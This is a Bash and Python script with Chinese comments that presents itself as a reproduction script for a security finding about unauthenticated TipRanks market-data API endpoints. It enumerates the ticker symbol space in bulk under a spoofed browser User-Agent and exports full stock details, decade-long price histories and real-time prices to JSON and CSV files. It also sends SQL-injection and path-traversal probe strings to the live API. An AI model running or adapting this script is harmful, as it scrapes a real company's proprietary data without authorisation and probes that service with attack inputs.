#!/usr/bin/env bash
# TipRanks market.tipranks.com /api/details/* 零鉴权行情数据批量导出（finding#182 复现脚本）
# 与 kb#819（marketsv3.tipranks.com 同族端点）配合使用：两台主机互相独立，都探一遍。
# 用法: UA="Mozilla/5.0 ..." OUT="./out" bash tipranks_market_details_unauth_export.sh
set -u
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
BASE="${BASE:-https://market.tipranks.com}"
OUT="${OUT:-./out}"; mkdir -p "$OUT"

echo "[*] 0) 对照：同产品受保护端点应 401（证明非全站开放）"
curl -s -A "$UA" -o /dev/null -w '  hedgefunds %{http_code}\n' \
  'https://tr-external-api-wa.azurewebsites.net/api/HedgeFunds/RecentTransactions'

echo "[*] 1) 冒烟：逗号 ticker 数组，零鉴权"
curl -s -A "$UA" -o "$OUT/smoke.json" -w '  smoke %{http_code} %{size_download}B\n' \
  "$BASE/api/details/getstockdetailsasync?id=AAPL,MSFT,GOOG,AMZN,NVDA,META,TSLA,BRK.B,JPM,V,UNH,XOM,WMT,LLY,JNJ,PG,MA,HD,CVX,ABBV,KO,PEP,COST,AVGO"
python3 - "$OUT/smoke.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
n=len(d) if isinstance(d,list) else 1
o=d[0] if isinstance(d,list) else d
print("  records=",n,"fields=",len(o))
print("  keys=",sorted(o.keys()))
PY

echo "[*] 2) 全市场明细枚举（符号空间分批，逗号拼接，按 ticker 去重落 CSV）"
python3 - "$BASE" "$UA" "$OUT" <<'PY'
import sys,json,urllib.request,urllib.parse,string,os,csv
from itertools import product
base,ua,out=sys.argv[1],sys.argv[2],sys.argv[3]
syms=[]
for n in (1,2,3):
    syms += [''.join(p) for p in product(string.ascii_uppercase, repeat=n)]
print("  symbol space =",len(syms))
seen={}; BATCH=1500
for i in range(0,len(syms),BATCH):
    chunk=syms[i:i+BATCH]
    url=base+"/api/details/getstockdetailsasync?id="+urllib.parse.quote(",".join(chunk))
    req=urllib.request.Request(url,headers={"User-Agent":ua})
    try:
        with urllib.request.urlopen(req,timeout=90) as r:
            body=r.read(); code=r.status
    except Exception as e:
        print("  batch",i//BATCH+1,"ERR",e); continue
    try:
        arr=json.loads(body)
    except Exception:
        print("  batch",i//BATCH+1,code,"non-json",len(body)); continue
    got=0
    for o in (arr if isinstance(arr,list) else [arr]):
        t=(o or {}).get("ticker")
        if t: seen[t]=o; got+=1
    print(f"  batch {i//BATCH+1:2d} {code} {len(body):>8}B real={got} cum_unique={len(seen)}")
json.dump(seen,open(os.path.join(out,"market_stockdetails_export.json"),"w"))
if seen:
    keys=sorted({k for v in seen.values() for k in v})
    with open(os.path.join(out,"market_stockdetails_export.csv"),"w",newline="") as f:
        w=csv.DictWriter(f,fieldnames=keys); w.writeheader()
        for v in seen.values(): w.writerow(v)
print("  TOTAL unique=",len(seen),"cols=",len(keys) if seen else 0)
PY

echo "[*] 3) 历史价格：单请求十年（本主机为日线，~70692 行 / ~8.9MB / ~73s）"
curl -s -m 240 -A "$UA" -o "$OUT/hist_MSFT.json" -w '  hist %{http_code} %{size_download}B %{time_total}s\n' \
  "$BASE/api/details/gethistoricalstockpricesasync?ticker=MSFT&startTime=2016-01-01&endTime=2026-11-09"
python3 - "$OUT/hist_MSFT.json" <<'PY'
import json,sys
d=json.load(open(sys.argv[1]))
rows=d if isinstance(d,list) else d.get("data") or d.get("rows") or d
print("  hist rows =",len(rows))
print("  sample =",rows[0] if rows else None)
PY

echo "[*] 4) 实时盘中级"
curl -s -A "$UA" -o "$OUT/realtime_AAPL.json" -w '  realtime %{http_code} %{size_download}B\n' \
  "$BASE/api/details/getrealtimeintradayprices?ticker=AAPL"

echo "[*] 5) 三国 x 涨跌榜"
for c in 1 2 3; do
  for cat in PercentGainers PercentLosers; do
    curl -s -A "$UA" -o /dev/null -w "  movers c=$c $cat %{http_code} %{size_download}B\n" \
      "$BASE/api/details/gettop10movers?countryId=$c&category=$cat"
  done
done

echo "[*] 6) 注入/穿越阴性对照（期望 200 空数组 []）"
for p in "AAPL'" "1 OR 1=1" "../../web.config"; do
  printf '  id=%-16s -> ' "$p"
  curl -s -A "$UA" -G --data-urlencode "id=$p" \
    "$BASE/api/details/getstockdetailsasync"; echo
done

echo "[*] 完成，产物在 $OUT"